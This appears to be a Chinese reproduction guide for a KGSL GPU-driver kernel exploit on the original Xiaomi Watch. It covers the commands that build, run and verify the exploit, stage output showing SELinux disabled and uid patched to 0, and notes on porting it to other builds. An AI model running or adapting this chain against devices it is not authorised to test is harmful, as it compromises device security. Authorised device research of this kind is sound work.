# 复现与验证

English version: [`reproduction.md`](reproduction.md)

## 前提

- 你拥有或明确获授权测试的硬件。
- 运行已验证 Android 9 构建的小米手表初代（`baiji`）。
- 打开 USB 调试，并让设备正常启动到 Android。
- Linux 主机，安装 `adb`、`bash`，以及 Zig 或 Android NDK r27。
- 建议每次重试前重启，确保 KGSL 驱动未处于挂死状态。

exploit 从 `adb shell` 身份（`uid 2000`）触发，并不是通用的 App 沙箱 exploit。

## 1. 编译

```bash
./scripts/build.sh
file bin/kgsl_baiji
```

预期得到静态链接的 32 位 ARM 可执行文件。使用 Zig 时编译目标为
`arm-linux-musleabihf`，生成的 ARM EABI 静态二进制可在手表的 armv7 Android
用户态运行。

产物有意保持未跟踪。可检查静态链接：

```bash
file bin/kgsl_baiji
readelf -h bin/kgsl_baiji
```

## 2. 检查目标

```bash
./scripts/check_target.sh
```

脚本应报告 `baiji`、Android 9、`armv7l`、`uid=2000(shell)`，且存在
`/dev/kgsl-3d0`。如果 fingerprint 或内核版本不同，脚本会警告，因为硬编码的
物理偏移可能不再匹配。

手动只读检查：

```bash
adb shell 'getprop ro.boot.hardware; getprop ro.build.version.release'
adb shell 'uname -a; id; getenforce; ls -l /dev/kgsl-3d0'
```

## 3. 运行

```bash
./scripts/run_exploit.sh
```

脚本将 `bin/kgsl_baiji` 推送到 `/data/local/tmp/kgsl_baiji`，清理陈旧的命令
通道文件，并在 180 秒超时内运行 exploit，然后等待
`/data/local/tmp/rootready`。

常见阶段输出包括：

```text
dual map orphan=... tracked=...
data signature hits=...
stage1 candidates=...
stage2 strong=...
verified page=... e0=... owner=...
selinux_enforcing before=1 after=0
uid/caps patched uid=0 euid=0
ptes cleared uid=0 euid=0
root worker pid=...
```

不要假设中间的数字每次开机都相同；候选页和 owner 映射取决于分配器状态。

## 4. 验证 root 通道

```bash
./scripts/root_cmd.sh 'id'
./scripts/root_cmd.sh 'getenforce; cat /proc/self/attr/current'
./scripts/root_cmd.sh 'ls -l /dev/block/by-name | head'
```

`id` 应包含 `uid=0(root)`；`getenforce` 应返回 `Permissive`。SELinux 上下文仍
是 `u:r:shell:s0`，因为链路修改的是 enforcing 开关和凭据，而不是执行 domain
转换。

## 5. 确认清理边界

重启会清除临时 root 状态：

```bash
adb reboot
```

设备重启后，`/data/local/tmp/rootready` 可能仍残留在文件系统中，但新的
`adb shell` 又会回到 `uid=2000(shell)`。不要把残留文件误认为仍然存活的 root。

## 故障排查

- **打开 `kgsl` 失败或驱动挂死：** 重启手表再试。失败的清理过程可能使 KGSL
  卡死，导致后续运行停在双重映射或 oracle 阶段。
- **`stage1 candidates=0` 或找不到 owner：** 分配器状态与本次运行不匹配。重启
  后重试；不要在不重启的情况下反复运行。
- **`uid/caps patched` 后仍未变成零：** 内核版本或凭据布局不同。可用
  `UIDONLY=1` 诊断，并基于对应内核源码重新推导 task/cred 偏移。
- **fingerprint 或内核不同：** 请先在自己的设备和内核源码上验证常量，不要用
  专有转储代替偏移推导。

## 移植说明

链路依赖 KGSL UAPI 布局、ARMv7 PTE 编码、直接映射基址、物理 task/凭据布局
以及 SELinux enforcing 地址。移植到其他构建时：

1. 从对应的公开内核源码验证 KGSL UAPI 结构和 ioctl 编号。
2. 重新验证页喷溅几何参数和 PTE 位掩码。
3. 从公开内核源码推导直接映射转换和 task/凭据偏移。
4. 定位 SELinux enforcing 符号，不要硬编码来自其他构建的转储地址。
5. 不要把设备原始转储提交到仓库。

## 仓库卫生

推送或分享前检查：

```bash
git status --short
git ls-files
```

确认没有暂存 `bin/`、镜像、转储、反汇编、厂商库或专有二进制。`.gitignore`
会忽略常见构建和转储后缀，但仍应人工检查文件清单。
